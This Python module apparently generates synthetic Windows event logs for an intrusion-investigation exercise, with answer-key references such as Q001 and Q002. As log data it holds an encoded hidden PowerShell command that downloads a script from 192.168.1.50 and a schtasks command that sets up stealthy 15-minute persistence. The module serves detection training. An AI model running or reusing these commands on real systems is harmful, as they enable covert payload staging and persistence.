"""
process_generator.py - Generates realistic attack chain telemetry.
Provides authentic process execution, Task Scheduler registration & execution,
action-start correlation (Event 200), network connections, and file drops.
All mandatory intrusion events are tagged to ensure they are never omitted.
"""

from __future__ import annotations
import random
from datetime import datetime, timedelta
from typing import Dict, Any, List

from .guid_utils import generate_deterministic_guid


class ProcessGenerator:
    """Manages the intrusion sequence telemetry including process, task, network, and file events."""

    def __init__(
        self,
        host: str = "WS-014",
        username: str = "analyst-user",
        host_ip: str = "192.168.1.14",
        seed: int = 42,
        start_time: str = "2026-11-07T08:00:00Z",
    ):
        self.host = host
        self.username = username
        self.host_ip = host_ip
        self.seed = seed
        self.start_time = start_time
        self.rng = random.Random(seed)
        self.user_sid = "S-1-5-21-2947285623-3829104857-1948291048-1001"

    def get_intrusion_sequence(self) -> List[Dict[str, Any]]:
        """
        Generates the mandatory target intrusion telemetry sequence.
        Evidence answering:
          - Q001: Target host with powershell.exe execution
          - Q002: Parent cmd.exe (PID 2200) -> powershell.exe (PID 4500)
        Includes:
          - Security Event ID 4688: Process creation for cmd.exe and powershell.exe stager
          - Sysmon Event ID 1: Process creation telemetry for powershell.exe stager with ProcessGuid
          - Sysmon Event ID 3: Outbound network connection to C2/staging server (192.168.1.50:80)
          - Sysmon Event ID 11: File creation telemetry (update.ps1) with matching ProcessGuid
          - Discovery commands (whoami)
          - Persistence registration (schtasks.exe process 4688 + Security 4698 Task Created with StartBoundary & SubjectUserSid)
          - Task Scheduler execution (Operational 100 Task Started + Operational 200 Action Started with separated ActionName & Arguments)
          - Process creation by Task Scheduler service (svchost.exe PID 1044 executing as analyst-user with complete command line)
        """
        b64_payload = (
            "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ADsAJABjAGwAaQBlAG4AdAAuAEQAbwB3AG4AbABvAGEAZABGAGkAbABlACgAJwBoAHQAdABwADoALwAvADEAOQAyAC4AMQA2ADgALgAxAC4ANQAwAC8AdQBwAGQAYQB0AGUALgBwAHMAMQAnACwAIAAnAEMAOgBcAFAAcgBvAGcAcgBhAG0ARABhAHQAYQBcAHUAcABkAGEAdABlAC4AcABzADEAJwApAA=="
        )

        # Seed-varied ephemeral port for PowerShell outbound connection
        ps_src_port = 49152 + (self.rng.randint(100, 2000))

        # Deterministic, unique task instance GUID linking Event 100, 200, and process correlation
        task_instance_guid = generate_deterministic_guid(self.seed, "task_instance", "SecurityCheck")

        # Deterministic, unique Sysmon ProcessGuid for the initial PowerShell stager (PID 4500)
        ps_process_guid = generate_deterministic_guid(self.seed, "process", "powershell_stager_4500")

        # Scheduled task timeline:
        # Task registration occurs at offset 252s (08:04:12Z)
        base_dt = datetime.fromisoformat(self.start_time.replace("Z", "+00:00"))
        reg_dt = base_dt + timedelta(seconds=252)
        reg_iso = reg_dt.strftime("%Y-%m-%dT%H:%M:%SZ")

        # StartBoundary at 08:19:00 (1140s offset), matching schtasks /ST 08:19 and 15m recurrence
        start_boundary_offset = 1140
        start_boundary_dt = base_dt + timedelta(seconds=start_boundary_offset)
        start_boundary_iso = start_boundary_dt.strftime("%Y-%m-%dT%H:%M:%SZ")
        st_time_str = start_boundary_dt.strftime("%H:%M")

        # First execution occurs at or shortly after StartBoundary (08:19:00 + delay)
        # Using task_jitter keeps rng state sequence identical for reproducibility
        task_jitter = self.rng.randint(0, 10)
        task_exec_base = start_boundary_offset + 12 + task_jitter

        task_action_cmd = "powershell.exe -W Hidden -File C:\\ProgramData\\update.ps1"
        task_action_exe = "powershell.exe"
        task_action_args = "-W Hidden -File C:\\ProgramData\\update.ps1"

        # XML representation for Windows Security Event ID 4698 TaskContent
        # Strictly compliant with Windows Task Scheduler schema (http://schemas.microsoft.com/windows/2004/02/mit/task)
        task_content_xml = (
            f'<?xml version="1.0"?>\n'
            f'<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">\n'
            f'  <RegistrationInfo>\n'
            f'    <Date>{reg_iso}</Date>\n'
            f'    <Author>{self.username}</Author>\n'
            f'    <Description>Periodic Security Check</Description>\n'
            f'  </RegistrationInfo>\n'
            f'  <Triggers>\n'
            f'    <TimeTrigger>\n'
            f'      <StartBoundary>{start_boundary_iso}</StartBoundary>\n'
            f'      <Enabled>true</Enabled>\n'
            f'      <Repetition>\n'
            f'        <Interval>PT15M</Interval>\n'
            f'        <StopAtDurationEnd>false</StopAtDurationEnd>\n'
            f'      </Repetition>\n'
            f'    </TimeTrigger>\n'
            f'  </Triggers>\n'
            f'  <Principals>\n'
            f'    <Principal id="Author">\n'
            f'      <UserId>{self.host}\\{self.username}</UserId>\n'
            f'      <LogonType>InteractiveToken</LogonType>\n'
            f'      <RunLevel>LeastPrivilege</RunLevel>\n'
            f'    </Principal>\n'
            f'  </Principals>\n'
            f'  <Actions Context="Author">\n'
            f'    <Exec>\n'
            f'      <Command>{task_action_exe}</Command>\n'
            f'      <Arguments>{task_action_args}</Arguments>\n'
            f'    </Exec>\n'
            f'  </Actions>\n'
            f'</Task>'
        )

        return [
            # 1. Interactive cmd.exe spawned by explorer.exe (PID 1120)
            {
                "event_type": "process_creation",
                "severity": "low",
                "host": self.host,
                "username": self.username,
                "subject_user_name": self.username,
                "target_user_name": self.username,
                "subject_domain_name": self.host,
                "subject_logon_id": "0x14A2B",
                "subject_user_sid": self.user_sid,
                "channel": "Security",
                "event_source": "Microsoft-Windows-Security-Auditing",
                "process_name": "cmd.exe",
                "process_id": 2200,
                "parent_process_name": "explorer.exe",
                "parent_process_id": 1120,
                "command_line": "C:\\Windows\\System32\\cmd.exe",
                "event_code": "4688",
                "time_offset_seconds": 130,
                "is_mandatory": True,
            },
            # 2. PowerShell launched from cmd.exe - Windows Security Event ID 4688 (Preserved without Sysmon ProcessGuid)
            # Q001: Host WS-014 | Q002: Parent cmd.exe PID 2200 -> powershell.exe PID 4500
            {
                "event_type": "process_creation",
                "severity": "low",
                "host": self.host,
                "username": self.username,
                "subject_user_name": self.username,
                "target_user_name": self.username,
                "subject_domain_name": self.host,
                "subject_logon_id": "0x14A2B",
                "subject_user_sid": self.user_sid,
                "channel": "Security",
                "event_source": "Microsoft-Windows-Security-Auditing",
                "process_name": "powershell.exe",
                "process_id": 4500,
                "parent_process_name": "cmd.exe",
                "parent_process_id": 2200,
                "command_line": f"powershell.exe -NoP -NonI -W Hidden -Enc {b64_payload}",
                "event_code": "4688",
                "time_offset_seconds": 160,
                "is_mandatory": True,
            },
            # 3. Corresponding Sysmon Event ID 1 (Process Creation) with ProcessGuid
            {
                "event_type": "sysmon_process_create",
                "severity": "low",
                "host": self.host,
                "username": self.username,
                "channel": "Microsoft-Windows-Sysmon/Operational",
                "event_source": "Microsoft-Windows-Sysmon",
                "process_name": "powershell.exe",
                "process_id": 4500,
                "process_guid": ps_process_guid,
                "parent_process_name": "cmd.exe",
                "parent_process_id": 2200,
                "command_line": f"powershell.exe -NoP -NonI -W Hidden -Enc {b64_payload}",
                "event_code": "1",
                "time_offset_seconds": 160,
                "is_mandatory": True,
            },
            # 4. Correlated network connection: powershell.exe downloads update.ps1 from 192.168.1.50:80 (Sysmon Event ID 3)
            {
                "event_type": "network_connection",
                "host": self.host,
                "username": self.username,
                "channel": "Microsoft-Windows-Sysmon/Operational",
                "event_source": "Microsoft-Windows-Sysmon",
                "process_name": "powershell.exe",
                "process_id": 4500,
                "process_guid": ps_process_guid,
                "source_ip": self.host_ip,
                "source_port": ps_src_port,
                "destination_ip": "192.168.1.50",
                "destination_port": 80,
                "protocol": "TCP",
                "direction": "outbound",
                "event_code": "3",  # Sysmon Event ID 3: Network connection detected
                "time_offset_seconds": 164,
                "is_mandatory": True,
            },
            # 5. File event: Sysmon Event ID 11 (FileCreate) for update.ps1 written by powershell.exe
            {
                "event_type": "file_event",
                "host": self.host,
                "username": self.username,
                "channel": "Microsoft-Windows-Sysmon/Operational",
                "event_source": "Microsoft-Windows-Sysmon",
                "process_name": "powershell.exe",
                "process_id": 4500,
                "process_guid": ps_process_guid,
                "file_path": "C:\\ProgramData\\update.ps1",
                "action": "create",
                "event_code": "11",  # Sysmon Event ID 11: File created
                "time_offset_seconds": 166,
                "is_mandatory": True,
            },
            # 6. Discovery: whoami.exe
            {
                "event_type": "process_creation",
                "severity": "low",
                "host": self.host,
                "username": self.username,
                "subject_user_name": self.username,
                "target_user_name": self.username,
                "subject_domain_name": self.host,
                "subject_logon_id": "0x14A2B",
                "subject_user_sid": self.user_sid,
                "channel": "Security",
                "event_source": "Microsoft-Windows-Security-Auditing",
                "process_name": "whoami.exe",
                "process_id": 4580,
                "parent_process_name": "powershell.exe",
                "parent_process_id": 4500,
                "command_line": "whoami.exe /priv",
                "event_code": "4688",
                "time_offset_seconds": 195,
                "is_mandatory": True,
            },
            # 7. Persistence registration process: schtasks.exe
            {
                "event_type": "process_creation",
                "severity": "low",
                "host": self.host,
                "username": self.username,
                "subject_user_name": self.username,
                "target_user_name": self.username,
                "subject_domain_name": self.host,
                "subject_logon_id": "0x14A2B",
                "subject_user_sid": self.user_sid,
                "channel": "Security",
                "event_source": "Microsoft-Windows-Security-Auditing",
                "process_name": "schtasks.exe",
                "process_id": 4712,
                "parent_process_name": "powershell.exe",
                "parent_process_id": 4500,
                "command_line": f'schtasks.exe /Create /SC MINUTE /MO 15 /ST {st_time_str} /TN "SecurityCheck" /TR "{task_action_cmd}" /F',
                "event_code": "4688",
                "time_offset_seconds": 250,
                "is_mandatory": True,
            },
            # 8. Proper Task Scheduler registration event: Security Event ID 4698 (A scheduled task was created)
            # Registered under analyst-user context with full TaskContent XML, StartBoundary, SubjectUserSid, action and interval
            {
                "event_type": "scheduled_task",
                "host": self.host,
                "username": self.username,
                "subject_user_name": self.username,
                "subject_domain_name": self.host,
                "subject_logon_id": "0x14A2B",
                "subject_user_sid": self.user_sid,
                "channel": "Security",
                "event_source": "Microsoft-Windows-Security-Auditing",
                "task_name": "\\SecurityCheck",
                "task_content": task_content_xml,
                "normalized_action": task_action_cmd,
                "normalized_schedule_interval": "PT15M",
                "is_synthetic_normalized": True,
                "command_line": task_action_cmd,
                "event_code": "4698",
                "time_offset_seconds": 252,
                "is_mandatory": True,
            },
            # 9. Proper Task Scheduler execution event: TaskScheduler Operational Event 100 (Task Started)
            # Correct execution identity: analyst-user (matches registration identity)
            {
                "event_type": "scheduled_task",
                "host": self.host,
                "username": self.username,
                "channel": "Microsoft-Windows-TaskScheduler/Operational",
                "event_source": "Microsoft-Windows-TaskScheduler",
                "task_name": "\\SecurityCheck",
                "task_instance_id": task_instance_guid,
                "event_code": "100",
                "time_offset_seconds": task_exec_base,
                "is_mandatory": True,
            },
            # 10. Proper Task Scheduler action-start event: TaskScheduler Operational Event 200 (Action Started)
            # Correlated with Event 100 via task_instance_id and running under analyst-user.
            # ActionName: powershell.exe, Arguments: -W Hidden -File C:\ProgramData\update.ps1
            # Strictly precedes process creation (Event 4688).
            {
                "event_type": "scheduled_task",
                "host": self.host,
                "username": self.username,
                "channel": "Microsoft-Windows-TaskScheduler/Operational",
                "event_source": "Microsoft-Windows-TaskScheduler",
                "task_name": "\\SecurityCheck",
                "task_instance_id": task_instance_guid,
                "action_name": task_action_exe,
                "arguments": task_action_args,
                "event_code": "200",
                "time_offset_seconds": task_exec_base + 1,
                "is_mandatory": True,
            },
            # 11. Scheduled task process execution: fired by Task Scheduler service (svchost.exe PID 1044)
            # Executed on behalf of analyst-user, running under analyst-user identity.
            # Retains complete command line: powershell.exe -W Hidden -File C:\ProgramData\update.ps1
            # Contains documented normalized correlation field linking the process to the task instance.
            {
                "event_type": "scheduled_process_execution",
                "severity": "low",
                "host": self.host,
                "username": self.username,
                "subject_user_name": "SYSTEM",
                "target_user_name": self.username,
                "subject_domain_name": "NT AUTHORITY",
                "subject_logon_id": "0x3E7",
                "subject_user_sid": "S-1-5-18",
                "channel": "Security",
                "event_source": "Microsoft-Windows-Security-Auditing",
                "process_name": "powershell.exe",
                "process_id": 4900,
                "parent_process_name": "svchost.exe",
                "parent_process_id": 1044,
                "command_line": task_action_cmd,
                "normalized_task_instance_id": task_instance_guid,
                "event_code": "4688",
                "time_offset_seconds": task_exec_base + 2,
                "is_mandatory": True,
            },
        ]
